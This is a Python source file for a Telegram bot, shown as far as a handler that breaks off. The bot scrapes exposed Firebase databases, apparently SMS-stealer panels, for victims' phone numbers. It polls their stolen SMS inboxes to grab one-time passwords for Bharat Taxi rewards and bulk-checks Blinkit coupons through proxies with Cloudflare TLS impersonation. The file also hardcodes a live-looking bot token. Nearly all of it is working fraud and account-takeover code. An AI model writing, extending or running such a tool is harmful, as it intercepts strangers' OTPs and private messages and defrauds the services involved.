# -*- coding: utf-8 -*-

import os, re, uuid, time, json, io, logging, threading
from datetime import datetime, timezone
from collections import defaultdict
from concurrent.futures import ThreadPoolExecutor, as_completed
import requests, urllib3, telebot
from telebot import types
from curl_cffi import requests as curl_requests   # Cloudflare TLS bypass

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ─── CONFIG ──────────────────────────────────────────────────────────────────
TELEGRAM_BOT_TOKEN = "9180072159:AAHXb_A4TzCxI6EYfpw8eQIqYl9dsxcgIAg"
ADMIN_ID = 6420941417

API_BASE_URL = "https://api.c2.moving.tech"
MERCHANT_ID = "BHARAT_TAXI"
SENDER_HASH = os.getenv("SENDER_HASH", "AEdL582H847")
DEVICE_TOKEN = os.getenv("DEVICE_TOKEN") or f"telegram-bot-{uuid.uuid4()}"

STORE_FILE = "reward_store.json"
VOUCHER_FILE = "reward_vouchers.txt"

# ─── BLINKIT ADVANCED CONFIG ─────────────────────────────────────────────────
BLINKIT_BASE = "https://blinkit.com"
BLINKIT_REQ_KEY = "c0e6868e-1180-400c-be51-f473479f1f0a"
BLINKIT_DEVICE_ID = str(uuid.uuid4())
BLINKIT_SESSION_UUID = str(uuid.uuid4())
BLINKIT_AUTH_KEY = None
BLINKIT_PINCODE = "201310"
BLINKIT_TIMEOUT = 60
BLINKIT_MAX_RETRIES = 3
BLINKIT_RETRY_DELAY = 2

# ─── PREMIUM EMOJIS (ZEROX_660) ──────────────────────────────────────────────
EMOJI_CHECK = "6267008582294705964"      # ✅
EMOJI_CROSS = "6267000941547885720"      # ❌
EMOJI_PARTY = "6267117038808870117"      # 🎉
EMOJI_FIRE = "6264785189394717307"       # 🔥
EMOJI_STAR = "6267118537752450044"       # 🌟
EMOJI_LIGHTNING = "6267107057304868214"  # ⚡️
EMOJI_HOURGLASS = "6267229004311303657"  # ⌛
EMOJI_ARROW = "6264699552041801361"      # ➡️
EMOJI_DIAMOND = "6264791387032523779"    # 💎
EMOJI_WARN = "6267039884016358504"       # ⚠️

def em(emoji_id: str, fallback: str = "•") -> str:
    return f'<tg-emoji emoji-id="{emoji_id}">{fallback}</tg-emoji>'

logging.basicConfig(level=logging.INFO, format="%(asctime)s | %(levelname)s | %(message)s")
logger = logging.getLogger(__name__)
bot = telebot.TeleBot(TELEGRAM_BOT_TOKEN)
user_sessions = {}

STORE = {"workers": 20, "log_channel": None, "force_channel": None, "fb_log_channel": None, "users": {}, "rewarded_nums": {}}
AUTO_RUNNING = False
START_TIME = 0
STATS = {"processed": 0, "wins": 0, "fails": 0, "skipped": 0, "panels_scanned": 0, "total_devices": 0, "current_panel": "None"}
LIVE_QUEUE, LIVE_MSG_ID, ADMIN_CHAT_ID, LIVE_LOCK = [], None, None, threading.Lock()
DEVICE_LOCK, DEVICE_LOCK_MUTEX = {}, threading.Lock()
USED_NUMBERS, USED_NUMBERS_LOCK = set(), threading.Lock()
OTP_WAIT_TIME = 25
session = requests.Session()
session.verify = False
MAX_AGE_MINUTES = 2880
ONLINE_STATUS_FIELDS = ("status", "online", "isOnline", "connected", "active")
ONLINE_TRUE_VALUES = {"true", "1", "online", "connected", "active", "yes"}
SMS_SUBPATHS = ["messages", "sms", "inbox", "Sms", "SMS", "callLogs", "calls", "notifications", "receivedSms", "smsList"]
PHONE_PATTERNS_WEIGHTED = [(re.compile(r'(?:phone|mobile|number|mob|no)[\s:]*(?:\+?91[\s-]?)?([6-9]\d{9})', re.I), 15), (re.compile(r'\b(?:\+91|91)?([6-9]\d{9})\b'), 10), (re.compile(r'[^0-9]([6-9]\d{9})[^0-9]'), 5)]
_states, _state_lock = {}, threading.Lock()

def set_state(uid, **data):
    with _state_lock: _states[uid] = data
def pop_state(uid):
    with _state_lock: return _states.pop(uid, None)
def get_state(uid):
    with _state_lock: return dict(_states.get(uid, {}))

def ib(text, cb=None, style=None, emoji_id=None):
    kw = {"text": text}
    if cb is not None: kw["callback_data"] = cb
    if emoji_id is not None: kw["icon_custom_emoji_id"] = emoji_id
    try:
        if style: kw["style"] = style
        return types.InlineKeyboardButton(**kw)
    except TypeError:
        kw.pop("icon_custom_emoji_id", None)
        kw.pop("style", None)
        return types.InlineKeyboardButton(**kw)

def load_store():
    global STORE, USED_NUMBERS
    if os.path.exists(STORE_FILE):
        try:
            with open(STORE_FILE, "r") as f:
                data = json.load(f)
                if "panels" in data and len(data["panels"]) > 0:
                    if str(ADMIN_ID) not in data.get("users", {}): data["users"][str(ADMIN_ID)] = {"name": "Admin", "wins": 0, "panels": []}
                    data["users"][str(ADMIN_ID)].setdefault("panels", []).extend(data["panels"])
                    del data["panels"]
                if "users" not in data: data["users"] = {}
                if "rewarded_nums" not in data: data["rewarded_nums"] = {}
                if "fb_log_channel" not in data: data["fb_log_channel"] = None
                STORE.update(data)
                USED_NUMBERS = set(data.get("used_numbers", []))
        except: pass
    STORE["workers"] = 20

def save_store():
    with open(STORE_FILE, "w") as f:
        data = dict(STORE)
        data["used_numbers"] = list(USED_NUMBERS)
        json.dump(data, f, indent=2)

def save_voucher(txt, owner_uid=None):
    fname = f"vouchers_{owner_uid}.txt" if owner_uid else VOUCHER_FILE
    try:
        with open(fname, "a", encoding="utf-8") as f:
            f.write(txt + "\n" + "="*40 + "\n")
    except Exception as e:
        logger.error(f"save_voucher error: {e}")

def add_to_queue(msg):
    logger.info(msg)
    with LIVE_LOCK:
        LIVE_QUEUE.append(msg)
        if len(LIVE_QUEUE) > 6: LIVE_QUEUE.pop(0)

def get_user_panels(uid):
    return STORE["users"].get(str(uid), {}).get("panels", [])

def is_user_joined(user_id):
    channel = STORE.get("force_channel")
    if not channel: return True
    try:
        member = bot.get_chat_member(channel, user_id)
        return member.status in ['member', 'administrator', 'creator']
    except: return True

def send_force_join_msg(chat_id, channel):
    kb = types.InlineKeyboardMarkup()
    try:
        btn_join = types.InlineKeyboardButton(text="Join Channel", url=f"https://t.me/{channel.replace('@', '')}", icon_custom_emoji_id=EMOJI_FIRE)
    except TypeError:
        btn_join = types.InlineKeyboardButton(text="📢 Join Channel", url=f"https://t.me/{channel.replace('@', '')}")
    kb.add(btn_join)
    kb.add(ib("Joined", "check_join", "success", EMOJI_CHECK))
    bot.send_message(chat_id, f"{em(EMOJI_WARN, '⚠️')} <b>Bot use karne ke liye pehle channel join karein!</b>", reply_markup=kb, parse_mode="HTML")

def get_progress_bar(percent):
    percent = min(100, max(0, int(percent)))
    return "[" + "█" * int(percent / 10) + "░" * (10 - int(percent / 10)) + f"] {percent}%"

def get_uptime():
    if not AUTO_RUNNING or START_TIME == 0: return "00:00:00"
    elapsed = int(time.time() - START_TIME)
    return f"{elapsed // 3600:02d}:{(elapsed % 3600) // 60:02d}:{elapsed % 60:02d}"

def main_reply_keyboard(user_id):
    kb = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.add("🏠 Main Menu", "📡 Live Status", "▶️ Start Scan", "⏹ Stop Scan")
    if str(user_id) == str(ADMIN_ID): kb.add("👑 Admin Panel")
    return kb

def main_inline_keyboard(uid):
    status = "SCANNING" if AUTO_RUNNING else "STOPPED"
    st_emoji = EMOJI_CHECK if AUTO_RUNNING else EMOJI_CROSS
    panels_count = len(get_user_panels(uid))
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.row(ib(f"Status: {status}", "noop", "primary", st_emoji))
    kb.row(ib("Start Scan", "start_scan", "success", EMOJI_FIRE), ib("Live Status", "live_status", "primary", EMOJI_DIAMOND))
    kb.row(ib("Add Panel", "add_panel", "success", EMOJI_ARROW), ib(f"My Panels ({panels_count})", "view_panels", "primary", EMOJI_STAR))
    kb.row(ib("JSON Generator", "json_generator", "success", EMOJI_LIGHTNING), ib("Number Checker", "export_json", "primary", EMOJI_CHECK))
    kb.row(ib("Vouchers", "view_vouchers", "primary", EMOJI_PARTY), ib("Rewarded Nums", "view_rewarded_nums", "success", EMOJI_STAR))
    kb.row(ib("Check Number", "check_number", "primary", EMOJI_DIAMOND), ib("Check Coupon", "check_coupon", "success", EMOJI_LIGHTNING))
    kb.row(ib("Remove One", "remove_panel_menu", "danger", EMOJI_CROSS), ib("Clear All", "clear_all_panels", "danger", EMOJI_CROSS))
    kb.row(ib("Clear Used", "clear_used", "danger", EMOJI_CROSS))
    if str(uid) == str(ADMIN_ID):
        kb.row(ib("ADMIN PANEL", "admin_panel", "success", EMOJI_STAR))
    return kb

def get_main_menu_text(user_id):
    return (
        f"{em(EMOJI_FIRE, '🔥')} <b>WELCOME TO BLINKIT & BHARAT TAXI HUNTER</b> {em(EMOJI_FIRE, '🔥')}\n\n"
        f"❤️ <b>Made with love by <a href='https://t.me/ayushhxsingh'>@ayushhxsingh</a></b>"
    )

def admin_panel_text():
    t_users = len(STORE.get("users", {}))
    t_wins = sum(u.get("wins", 0) for u in STORE.get("users", {}).values())
    return (
        f"{em(EMOJI_STAR, '🌟')} <b>ADMIN PANEL</b> {em(EMOJI_STAR, '🌟')}\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"{em(EMOJI_DIAMOND, '💎')} <b>Users:</b> {t_users}\n"
        f"{em(EMOJI_PARTY, '🎉')} <b>User Wins:</b> {t_wins}\n"
        f"{em(EMOJI_FIRE, '🔥')} <b>Log Ch:</b> {STORE.get('log_channel')}\n"
        f"{em(EMOJI_CHECK, '✅')} <b>Force Ch:</b> {STORE.get('force_channel')}\n"
        f"{em(EMOJI_LIGHTNING, '⚡️')} <b>FB Log Ch:</b> {STORE.get('fb_log_channel')}\n"
        f"━━━━━━━━━━━━━━━━━━━━━"
    )

def admin_inline_keyboard():
    kb = types.InlineKeyboardMarkup(row_width=2)
    kb.row(ib("Set Log Ch", "set_log_ch", "primary", EMOJI_FIRE), ib("Set Force Ch", "set_force_ch", "primary", EMOJI_CHECK))
    kb.row(ib("Set FB Log Ch", "set_fb_log_ch", "primary", EMOJI_LIGHTNING), ib("View Users", "view_all_users", "success", EMOJI_DIAMOND))
    kb.row(ib("Back", "back_menu", "danger", EMOJI_ARROW))
    return kb

# ─── FIREBASE EXTRACTION ─────────────────────────────────────────────────────
def _is_online(dev):
    for field in ONLINE_STATUS_FIELDS:
        raw = dev.get(field)
        if raw is None: continue
        if isinstance(raw, bool): return raw
        if isinstance(raw, int): return raw == 1
        if str(raw).lower().strip() in ONLINE_TRUE_VALUES: return True
    return False

def _clean_phone(raw):
    if not raw: return None
    digits = re.sub(r"\D", "", str(raw))
    if len(digits) >= 10: return digits[-10:] if digits[-10] in "6789" else None
    return None

def _phone_from_device_fields(dev):
    sims = dev.get("sims", [])
    if isinstance(sims, dict): sims = list(sims.values())
    if isinstance(sims, list):
        for sim in sims[:2]:
            if isinstance(sim, dict):
                for k in ("phoneNumber", "phone", "number", "mobNo", "mob"):
                    p = _clean_phone(sim.get(k))
                    if p: return p
    for k in ("mobNo", "mob", "phoneNumber", "phone", "number", "mobile"):
        p = _clean_phone(dev.get(k))
        if p: return p
    return None

def _phones_from_messages(msgs, top_n=10):
    counts = {}
    for msg in (msgs.values() if isinstance(msgs, dict) else msgs):
        if not isinstance(msg, dict): continue
        text = str(msg.get("body") or msg.get("message") or msg.get("text") or msg.get("content") or "")
        for pat, score in PHONE_PATTERNS_WEIGHTED:
            for num in pat.findall(text):
                p = _clean_phone(num)
                if p: counts[p] = counts.get(p, 0) + score
    return sorted(counts.keys(), key=lambda x: counts[x], reverse=True)[:top_n]

def _fetch_phones_from_firebase(fb_session, firebase_url, cid, top_n=10):
    for sub in SMS_SUBPATHS:
        try:
            r = fb_session.get(f"{firebase_url}{sub}/{cid}.json", timeout=8)
            if r.status_code == 200 and isinstance(r.json(), dict): 
                res = _phones_from_messages(r.json(), top_n)
                if res: return res
        except: pass
    return []

def _load_firebase_root(firebase_url):
    for key in ["clients", "devices", "users", "Clients", "Devices", "client", "device", "phones", "mobiles"]:
        try:
            r = requests.get(f"{firebase_url}{key}.json", timeout=12, verify=False)
            if r.status_code == 200 and isinstance(r.json(), dict) and len(r.json()) > 0: return key, r.json()
        except: continue
    return None, None

def extract_devices(firebase_url, log_func):
    root_key, raw_data = _load_firebase_root(firebase_url)
    if not raw_data: 
        log_func(f"{em(EMOJI_WARN, '⚠️')} Firebase root data nahi mila.")
        return []
    
    all_devs = {cid: d for cid, d in raw_data.items() if isinstance(d, dict)}
    online = {cid: d for cid, d in all_devs.items() if _is_online(d)}
    
    fb_sess = requests.Session()
    fb_sess.verify = False
    
    active_cids = set()
    for sub in SMS_SUBPATHS:
        try:
            r = fb_sess.get(f"{firebase_url}{sub}.json?shallow=true", timeout=10)
            if r.status_code == 200 and isinstance(r.json(), dict):
                active_cids.update(r.json().keys())
        except: pass
        
    candidates = {cid: d for cid, d in online.items() if cid in active_cids}
    if not candidates:
        candidates = {cid: d for cid, d in all_devs.items() if cid in active_cids}
    if not candidates:
        candidates = online if online else all_devs
        
    log_func(f"{em(EMOJI_DIAMOND, '💎')} Scanning {len(candidates)} devices from Firebase...")
    
    res = []
    lock = threading.Lock()
    
    def proc(item):
        cid, dev = item
        p_list = [_phone_from_device_fields(dev)] if _phone_from_device_fields(dev) else _fetch_phones_from_firebase(fb_sess, firebase_url, cid)
        if p_list and p_list[0]:
            with lock: res.append({"client_id": cid, "phones": p_list, "age_min": 0})
            
    with ThreadPoolExecutor(max_workers=50) as ex:
        futures = [ex.submit(proc, item) for item in candidates.items()]
        for f in as_completed(futures):
            try: f.result()
            except: pass
            
    fb_sess.close()
    return res

# ─── OTP EXTRACTION & WAIT ───────────────────────────────────────────────────
def _extract_otp_from_body(body):
    if not body: return None, 0
    body = str(body)
    candidates = {}
    strong_patterns = [
        r'(?:otp|code|pin|passcode|verification\s*code)[\s:=]*(\d{4})\b',
        r'\b(\d{4})\s+(?:is\s+(?:your|the)\s+)?(?:otp|code|pin|passcode|verification)',
        r'(?:otp|code|pin|verification)[^\d]{0,40}?(\d{4})\b',
    ]
    for pat in strong_patterns:
        for m in re.finditer(pat, body, re.I):
            o = m.group(1)
            candidates[o] = candidates.get(o, 0) + 100
    for m in re.finditer(r'\b(\d{4})\b', body):
        o = m.group(1)
        n = int(o)
        if 1900 <= n <= 2099: continue
        if o in ("0000", "1111", "2222", "3333", "4444", "5555", "6666", "7777", "8888", "9999", "1234", "4321"): continue
        candidates[o] = candidates.get(o, 0) + 5
    if not candidates: return None, 0
    best = max(candidates, key=candidates.get)
    return best, candidates[best]

def get_latest_key(panel, cid):
    numeric_best = None
    string_best = None
    for sub in SMS_SUBPATHS:
        try:
            r = session.get(f'{panel}{sub}/{cid}.json?orderBy="$key"&limitToLast=1', timeout=5)
            if r.status_code == 200 and isinstance(r.json(), dict) and r.json():
                k = list(r.json().keys())[0]
                try:
                    iv = int(k)
                    if numeric_best is None or iv > int(numeric_best): numeric_best = k
                except (ValueError, TypeError):
                    if string_best is None or str(k) > str(string_best): string_best = k
        except: pass
    return numeric_best or string_best

def _is_newer_key(k, last_key):
    if last_key is None or last_key == "": return True
    try: return int(k) > int(last_key)
    except (ValueError, TypeError): return str(k) > str(last_key)

def wait_for_otp(panel, cid, last_key, log_func, phone):
    if last_key is None: last_key = str(int(time.time() * 1000))
    deadline = time.time() + OTP_WAIT_TIME
    def _fetch(sub, timeout):
        try:
            r = session.get(f'{panel}{sub}/{cid}.json?orderBy="$key"&limitToLast=30', timeout=timeout)
            if r.status_code == 200 and isinstance(r.json(), dict): return r.json()
        except: pass
        return None
    with ThreadPoolExecutor(max_workers=5) as ex:
        while time.time() < deadline:
            if not AUTO_RUNNING: return None
            per_req_timeout = max(1, min(3, deadline - time.time()))
            candidates = []
            futures = [ex.submit(_fetch, s, per_req_timeout) for s in SMS_SUBPATHS]
            for f in as_completed(futures):
                try:
                    data = f.result()
                    if not data: continue
                    for k, msg in data.items():
                        if not isinstance(msg, dict): continue
                        if not _is_newer_key(k, last_key): continue
                        body   = str(msg.get("message") or msg.get("body") or msg.get("text") or "")
                        sender = str(msg.get("sender") or msg.get("address") or "").upper()
                        if not body: continue
                        otp, score = _extract_otp_from_body(body)
                        if not otp: continue
                        is_bharat = any(x in sender for x in ("BHARAT", "TAXI", "MOVING", "BTTAXI", "BHTAXI", "BHRT", "SHATXI")) or any(x in body.upper() for x in ("BHARAT", "TAXI", "MOVING", "OTP"))
                        if is_bharat: score += 1000
                        try: ts = int(k)
                        except (ValueError, TypeError): ts = 0
                        candidates.append((score, ts, otp, sender))
                except Exception: pass
            if candidates:
                candidates.sort(key=lambda x: (x[0], x[1]), reverse=True)
                _, _, otp, sender = candidates[0]
                log_func(f"{em(EMOJI_HOURGLASS, '📩')} Fresh OTP mila: {otp} (from: {sender})")
                return otp
            time.sleep(min(1, max(0, deadline - time.time())))
    return None

# ─── BLINKIT COUPON CHECKER (ADVANCED) ───────────────────────────────────────
def extract_blinkit_product(data):
    """Recursively find a valid product_id and merchant_id from Blinkit search JSON."""
    if isinstance(data, dict):
        if "product_id" in data and "merchant_id" in data:
            return {"product_id": data["product_id"], "merchant_id": data["merchant_id"]}
        for k, v in data.items():
            res = extract_blinkit_product(v)
            if res: return res
    elif isinstance(data, list):
        for item in data:
            res = extract_blinkit_product(item)
            if res: return res
    return None

def get_blinkit_auth_key(proxy=None, force_test=False):
    global BLINKIT_AUTH_KEY
    if BLINKIT_AUTH_KEY and not force_test: return BLINKIT_AUTH_KEY
    try:
        kwargs = {"impersonate": "chrome131"}
        if proxy: kwargs["proxies"] = proxy
        c = curl_requests.Session(**kwargs)
        headers = {
            "user-agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
            "req_key": BLINKIT_REQ_KEY, "app_client": "consumer_web", "platform": "desktop_web", "accept": "application/json",
        }
        r = c.get(f"{BLINKIT_BASE}/v2/accounts/auth_key/", headers=headers, timeout=20)
        if r.status_code == 200:
            key = r.json().get("auth_key")
            if key: BLINKIT_AUTH_KEY = key; return key
        return None
    except Exception: return None

def _try_blinkit_cart(coupon_code, auth_key, proxy):
    headers = {
        "accept": "application/json", "content-type": "application/json",
        "user-agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
        "device_id": BLINKIT_DEVICE_ID, "session_uuid": BLINKIT_SESSION_UUID,
        "auth_key": auth_key, "pincode": BLINKIT_PINCODE, "app_client": "consumer_web", "platform": "desktop_web",
    }
    kwargs = {"impersonate": "chrome131"}
    if proxy: kwargs["proxies"] = proxy
    c = curl_requests.Session(**kwargs)

    # Step 1: Search for a product to test (Amul Ice Cream)
    search_payload = {"q": "amul ice cream", "search_type": "type_to_search"}
    s_res = c.post(f"{BLINKIT_BASE}/v1/layout/search", json=search_payload, headers=headers, timeout=20)
    
    if s_res.status_code != 200:
        return False, f"Search API Error (HTTP {s_res.status_code})"
        
    prod_info = extract_blinkit_product(s_res.json())
    if not prod_info:
        return False, "Product nahi mila (Check pincode or try again)"

    # Step 2: Add to cart and apply coupon
    payload = {
        "items": [{"product_id": prod_info["product_id"], "merchant_id": prod_info["merchant_id"], "quantity": 1}],
        "promo_codes": [coupon_code]
    }
    
    c_res = c.post(f"{BLINKIT_BASE}/v5/carts", json=payload, headers=headers, timeout=BLINKIT_TIMEOUT)
    if c_res.status_code != 200:
        return False, f"Cart API Error (HTTP {c_res.status_code})"

    cart_data = c_res.json().get("cart_data", {})
    bill = cart_data.get("bill_details", {})
    validations = cart_data.get("validations", [])

    # Extract exact messages (e.g., "Min cart value 101", "Only Amul applies")
    error_msgs = [v.get("message") for v in validations if v.get("message")]
    
    if bill.get("payable_amount") is not None and bill.get("total_mrp") is not None:
        if bill["payable_amount"] < bill["total_mrp"]:
            discount = bill["total_mrp"] - bill["payable_amount"]
            return True, f"{em(EMOJI_CHECK, '✅')} <b>CODE IS VALID!</b>\n💰 Discount: ₹{discount}"
        else:
            if error_msgs:
                err_str = "\n".join([f"• {msg}" for msg in error_msgs])
                return True, f"{em(EMOJI_CROSS, '❌')} <b>INVALID / CONDITIONS NOT MET:</b>\n{err_str}"
            return True, f"{em(EMOJI_CROSS, '❌')} <b>INVALID:</b> Code apply nahi hua (No discount)."
            
    if error_msgs:
        err_str = "\n".join([f"• {msg}" for msg in error_msgs])
        return True, f"{em(EMOJI_CROSS, '❌')} <b>INVALID:</b>\n{err_str}"

    return False, "Bill details missing or unknown error"

def test_blinkit_coupon(coupon_code, proxy=None):
    try:
        auth_key = get_blinkit_auth_key(proxy)
        if not auth_key: return f"{em(EMOJI_CROSS, '❌')} Failed to get Blinkit Auth Key (Proxy issue)"
        
        for attempt in range(1, BLINKIT_MAX_RETRIES + 1):
            try:
                _, result = _try_blinkit_cart(coupon_code, auth_key, proxy)
                return result
            except Exception as e:
                if attempt < BLINKIT_MAX_RETRIES: time.sleep(BLINKIT_RETRY_DELAY); continue
                return f"{em(EMOJI_CROSS, '❌')} API Error: {str(e)[:100]}"
    except Exception as e: return f"{em(EMOJI_CROSS, '❌')} API Error: {str(e)[:100]}"

# ─── JSON EXPORT & CUSTOM GEN ────────────────────────────────────────────────
def do_export_json(chat_id, url):
    bot.send_message(chat_id, f"{em(EMOJI_HOURGLASS, '⌛')} Firebase scan ho raha hai...", parse_mode="HTML")
    devs = extract_devices(url, lambda x: None)
    all_fresh = set()
    used_count = 0
    for d in devs:
        for ph in d["phones"]:
            if ph not in USED_NUMBERS: all_fresh.add(ph)
            else: used_count += 1
    if used_count > 0:
        bot.send_message(chat_id, f"{em(EMOJI_CROSS, '❌')} {used_count} used numbers ko filter kar diya gaya hai.", parse_mode="HTML")
    if not all_fresh:
        bot.send_message(chat_id, f"{em(EMOJI_WARN, '⚠️')} Koi fresh (unused) number nahi mila is panel mein.", parse_mode="HTML")
        return
    data = {"panel": url, "extracted_at": datetime.now(timezone.utc).isoformat(), "total_blinkit_new_numbers": len(all_fresh), "numbers": list(all_fresh)}
    file_obj = io.BytesIO(json.dumps(data, indent=4).encode('utf-8'))
    file_obj.name = f"blinkit_new_{url.split('//')[1].split('.')[0][:10]}.json"
    bot.send_document(chat_id, file_obj, caption=f"{em(EMOJI_CHECK, '✅')} <b>{len(all_fresh)}</b> Blinkit Fresh Numbers mil gaye!", parse_mode="HTML")

def generate_custom_json(chat_id, url, phone):
    bot.send_message(chat_id, f"{em(EMOJI_HOURGLASS, '⌛')} Firebase se `{phone}` ka data nikal raha hoon...", parse_mode="HTML")
    devs = extract_devices(url, lambda x: None)
    target_device = next((d for d in devs if phone in d["phones"]), None)
    if not target_device:
        bot.send_message(chat_id, f"{em(EMOJI_CROSS, '❌')} `{phone}` is panel mein nahi mila ya offline hai.", parse_mode="HTML")
        return
    output = {"mobile": phone, "access_token": f"v2::{uuid.uuid4()}"}
    file_obj = io.BytesIO(json.dumps(output, indent=4).encode('utf-8'))
    file_obj.name = f"{phone}.json"
    bot.send_document(chat_id, file_obj, caption=f"{em(EMOJI_CHECK, '✅')} <b>JSON Generated for {phone}</b>", parse_mode="HTML")

def parse_proxy(proxy_str):
    if not proxy_str: return None
    p = proxy_str.strip()
    if not p: return None
    if "://" in p: return {"http": p, "https": p}
    parts = p.split(":")
    if len(parts) == 2: return {"http": f"http://{p}", "https": f"http://{p}"}
    if len(parts) == 4:
        host, port, user, pw = parts
        u = f"http://{user}:{pw}@{host}:{port}"
        return {"http": u, "https": u}
    return {"http": f"http://{p}", "https": f"http://{p}"}

def normalize_phone(text):
    digits = re.sub(r"\D", "", text or "")
    if len(digits) == 12 and digits.startswith("91"): digits = digits[2:]
    return digits if len(digits) == 10 else None

def _parse_firebase_urls(raw_text):
    added = 0
    for part in re.split(r'[\n,]+', raw_text):
        url = part.strip().strip('"').strip("'")
        if ("firebaseio.com" in url or "firebasedatabase.app" in url):
            if not url.endswith("/"): url += "/"
            added += 1
    return added

# ─── BOT HANDLERS ────────────────────────────────────────────────────────────
@bot.message_handler(commands=["start", "menu"])
def start_command(message):
    global ADMIN_CHAT_ID
    ADMIN_CHAT_ID = message.chat.id
    if "users" not in STORE: STORE["users"] = {}
    STORE["users"][str(message.from_user.id)] = {"name": message.from_user.first_name, "wins": STORE["users"].get(str(message.from_user.id), {}).get("wins", 0)}
    save_store()
    if not is_user_joined(message.from_user.id) and str(message.from_user.id) != str(ADMIN_ID):
        send_force_join_msg(message.chat.id, STORE["force_channel"]); return
    try:
        with open('image.jpg', 'rb') as photo:
            bot.send_photo(message.chat.id, photo, caption=get_main_menu_text(message.from_user.id), parse_mode="HTML")
        bot.send_message(message.chat.id, f"{em(EMOJI_ARROW, '➡️')} <b>Niche diye gaye buttons se control karein:</b>", parse_mode="HTML", reply_markup=main_inline_keyboard(message.from_user.id))
    except FileNotFoundError:
        bot.send_message(message.chat.id, get_main_menu_text(message.from_user.id) + f"\n\n{em(EMOJI_ARROW, '➡️')} <b>Control Panel:</b>", parse_mode="HTML", reply_markup=main_inline_keyboard(message.from_user.id))

@bot.message_handler(content_types=['document'])
def handle_document(message):
    try:
        uid = str(message.from_user.id)
        text = bot.download_file(bot.get_file(message.document.file_id).file_path).decode('utf-8')
        added, dups = 0, 0
        valid_urls = []
        if "users" not in STORE: STORE["users"] = {}
        if uid not in STORE["users"]: STORE["users"][uid] = {"name": "User", "wins": 0, "panels": []}
        if "panels" not in STORE["users"][uid]: STORE["users"][uid]["panels"] = []
        
        for part in re.split(r'[\n,]+', text):
            url = part.strip().strip('"').strip("'")
            if ("firebaseio.com" in url or "firebasedatabase.app" in url):
                if not url.endswith("/"): url += "/"
                if url not in STORE["users"][uid]["panels"]:
                    STORE["users"][uid]["panels"].append(url)
                    valid_urls.append(url)
                    added += 1
                else:
                    dups += 1
                    
        save_store()
        if added > 0:
            total_active = len(STORE["users"][uid]["panels"])
            success_msg = (
                f"{em(EMOJI_PARTY, '🎉')} <b>Firebase Panels Successfully Loaded!</b>\n\n"
                f"📁 <b>File:</b> {message.document.file_name}\n"
                f"🔍 <b>Total Found:</b> {added + dups}\n"
                f"✅ <b>Newly Added:</b> {added}\n"
                f"⚠️ <b>Duplicates:</b> {dups}\n"
                f"📊 <b>Total Active Panels:</b> {total_active}"
            )
            bot.reply_to(message, success_msg, reply_markup=main_inline_keyboard(uid), parse_mode="HTML")
            
            fb_ch = STORE.get("fb_log_channel")
            if fb_ch:
                fwd_msg = f"{em(EMOJI_LIGHTNING, '🔗')} <b>New Firebase File Uploaded!</b>\n👤 User: {message.from_user.first_name} (<code>{uid}</code>)\n📁 File: {message.document.file_name}\n➕ Added: {added}\n\n" + "\n".join(valid_urls)
                try: bot.send_message(fb_ch, fwd_msg, parse_mode="HTML")
                except: pass
        else:
            bot.reply_to(message, f"{em(EMOJI_CROSS, '❌')} No new valid URLs found.", parse_mode="HTML")
    except Exception as e:
        bot.reply_to(message, f"{em(EMOJI_CROSS, '❌')} Error: {e}", parse_mode="HTML")

@bot.message_handler(func=lambda m: True)
def handle_message(message):
    global ADMIN_CHAT_ID
    ADMIN_CHAT_ID = message.chat.id
    uid, text, st = message.from_user.id, (message.text or "").strip(), get_state(message.from_user.id)

    if not is_user_joined(uid) and str(uid) != str(ADMIN_ID):
        send_force_join_msg(message.chat.id, STORE["force_channel"]); return

    if text == "👑 Admin Panel" and str(uid) == str(ADMIN_ID):
        bot.send_message(message.chat.id, admin_panel_text(), parse_mode="HTML", reply_markup=admin_inline_keyboard())
        return

    if st.get("step") == "export_json":
        url = text
        if "firebase" not in url: bot.send_message(message.chat.id, f"{em(EMOJI_CROSS, '❌')} Invalid URL.", parse_mode="HTML"); return
        if not url.endswith("/"): url += "/"
        pop_state(uid); threading.Thread(target=do_export_json, args=(message.chat.id, url), daemon=True).start(); return

    if st.get("step") == "custom_json_url":
        url = text
        if "firebase" not in url: bot.send_message(message.chat.id, f"{em(EMOJI_CROSS, '❌')} Invalid URL.", parse_mode="HTML"); return
        if not url.endswith("/"): url += "/"
        set_state(uid, step="custom_json_phone", fb_url=url)
        bot.send_message(message.chat.id, f"{em(EMOJI_ARROW, '➡️')} Ab us number ko daalein jiska JSON generate karna hai:", parse_mode="HTML")
        return

    if st.get("step") == "custom_json_phone":
        phone = normalize_phone(text)
        if not phone: bot.send_message(message.chat.id, f"{em(EMOJI_CROSS, '❌')} Invalid 10-digit number.", parse_mode="HTML"); return
        fb_url = st.get("fb_url")
        pop_state(uid)
        threading.Thread(target=generate_custom_json, args=(message.chat.id, fb_url, phone), daemon=True).start()
        return

    if st.get("step") == "check_proxy":
        proxy_text = text.strip()
        if proxy_text.lower() in ("skip", "no", "-", "none", ""):
            proxy = None
            bot.send_message(message.chat.id, f"{em(EMOJI_WARN, '⚠️')} Proxy skip kiya. Bina proxy try karunga...", parse_mode="HTML")
        else:
            proxy = parse_proxy(proxy_text)
            testing = bot.send_message(message.chat.id, f"{em(EMOJI_HOURGLASS, '⌛')} Proxy test ho raha hai...", parse_mode="HTML")
            key = get_blinkit_auth_key(proxy, force_test=True)
            if not key:
                bot.edit_message_text(f"{em(EMOJI_CROSS, '❌')} <b>Proxy fail</b> — Blinkit reach nahi ho raha.\n\nDobara proxy bhejein ya <b>'skip'</b> likhein.", message.chat.id, testing.message_id, parse_mode="HTML")
                return
            bot.edit_message_text(f"{em(EMOJI_CHECK, '✅')} <b>Proxy working!</b>", message.chat.id, testing.message_id, parse_mode="HTML")

        set_state(uid, step="check_coupon", proxy=proxy)
        bot.send_message(message.chat.id, f"{em(EMOJI_PARTY, '🎉')} <b>Step 2/2 — Coupon</b>\n\nAb apna Blinkit Coupon Code bhejein (jaise: <code>BLAMUL123</code>):", parse_mode="HTML")
        return

    if st.get("step") == "check_coupon":
        proxy = st.get("proxy")
        pop_state(uid)
